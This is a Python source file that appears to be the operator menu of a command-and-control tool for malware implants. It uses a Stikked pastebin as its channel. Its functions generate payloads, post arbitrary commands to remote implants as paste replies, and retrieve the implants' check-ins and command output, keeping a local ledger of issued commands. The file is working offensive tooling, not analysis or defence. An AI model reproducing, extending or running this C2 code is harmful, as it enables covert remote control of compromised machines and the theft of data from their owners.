from src.serverSettings import *
from src.listeners import *
from src.serverInterface import *
from src.files import *
from src.payload_generator import *



def home(reminderText=""):

    homeScreen()
    print(reminderText)
    selection = input("Option: ")
    clearScreen()
    
    match selection:
        case "0":
            initialize()
            home()

        case "1":
            viewSettings()
            home()
        
        case "2":
            viewListeners()
            home()

        case "3":
            viewFiles()
            home()

        case "4":
            postListener()
            waitToContinue()
            clearScreen()
            home()

        case "5":
            postFile()
            waitToContinue()
            clearScreen()
            home()

        case "6":
            sendCommands()
            home()

        case "7":
            pass
            home()

        case "8":
            getCmdQueue()
            home()

        case "9":
            generatePayload()
            waitToContinue()
            clearScreen()
            home()

        case "10":
            exit()
        case _:
            home("Please enter a number selection.")


def load():
    clearScreen()
    splashScreen()
    
    config = readConfig()
    if(not config["server_data"]["initialized"]):
        initialize()

def viewFiles():
    filesList = getFiles()
    displayList(filesList)
    waitToContinue()
    clearScreen()

def viewListeners():
    listenersList = getListeners()
    displayList(listenerDisplayList(listenersList))
    waitToContinue()
    clearScreen()
    
def getCmdQueue():
    listenersList = getListeners()
    displayList(listenerDisplayList(listenersList))
    selection = input("Select Listener by ID to view commands\n ID: ").strip()

    listener = getListenerById(selection)
    if listener is None:
        print("Error: No listener found with that ID.")
        waitToContinue()
        clearScreen()
        return

    try:
        paste = getPostByID(selection)
        print(f"\n[Listener paste - {selection}]")
        print(paste.get("raw", ""))
    except Exception as e:
        print(f"Could not load original paste: {e}")

    # Commands issued to this listener, from the local ledger in serverConfig.json
    replies = listener.get("replies", [])
    if replies:
        for entry in replies:
            pid = entry.get("pid", "")
            header = f"\n[Command - {pid}] (sent {entry.get('sent', '?')})"
            try:
                cmd_paste = getPostByID(pid)
                print(header)
                print(cmd_paste.get("raw", ""))
            except Exception:
                print(header)
                if entry.get("command"):
                    print(entry["command"])
                    print("(paste no longer on Stikked; shown from local ledger)")
                else:
                    print("(paste no longer on Stikked and not in local ledger)")
    else:
        print("\n(No commands issued to this listener)")

    # Implant reports: check-ins and command output (ACK: <name> pastes).
    # New ones are fetched from Stikked and cached into the local config.
    print("\n--- Implant reports (check-ins / command output) ---")
    acks = listener.get("acks", [])
    cached_pids = {a.get("pid") for a in acks}

    try:
        ack_ids = getAckIDs(listener["name"])
    except Exception as e:
        print(f"Could not fetch recent pastes from Stikked: {e}")
        ack_ids = []

    for pid in ack_ids:
        if pid in cached_pids:
            continue
        try:
            ack_paste = getPostByID(pid)
            raw = ack_paste.get("raw", "")
            print(f"\n[Report - {pid}] (new)")
            print(raw)
            addAckToListener(selection, pid, raw)
        except Exception as e:
            print(f"Could not load report {pid}: {e}")

    for a in acks:
        print(f"\n[Report - {a.get('pid')}] (cached {a.get('fetched', '?')})")
        print(a.get("raw", ""))

    if not ack_ids and not acks:
        print("(No implant reports yet)")

    waitToContinue()
    clearScreen()

def sendCommands():
    listenersList = getListeners()
    displayList(listenerDisplayList(listenersList))
    selection = input("Select Listener by ID to send commands\n ID: ").strip()
    if not selection:
        print("No ID entered.")
        waitToContinue()
        clearScreen()
        return

    listener = getListenerById(selection)
    if listener is None:
        print("Error: No listener found with that ID.")
        waitToContinue()
        clearScreen()
        return

    print("Enter command text (blank line alone to finish):")
    lines = []
    while True:
        line = input()
        if line == "":
            break
        lines.append(line)
    commands = "\n".join(lines)

    if not commands:
        print("No command text entered; nothing sent.")
        waitToContinue()
        clearScreen()
        return

    expire_input = input("Expiration in minutes (leave blank for no expiry): ").strip()
    expire = expire_input if expire_input.isdigit() else None

    title = "RE: " + listener["name"]
    try:
        response = replyPost(commands, title, reply_to_pid=selection, expire=expire)
        if response.status_code == 200:
            reply_pid = response.text.strip()[-8:]
            addReplyToListener(selection, reply_pid, commands)
            print("Commands posted: " + response.text.strip())
            print("Recorded in ledger: " + reply_pid)
        else:
            print("Error: Unexpected response " + str(response.status_code))
    except Exception as e:
        print(f"Could not post commands: {e}")

    waitToContinue()
    clearScreen()

def viewSettings():
    settingsDictionary = getSettings()
    displayDictionary(settingsDictionary)
    waitToContinue()
    clearScreen()


def waitToContinue():
    input("Press [Enter] to continue:")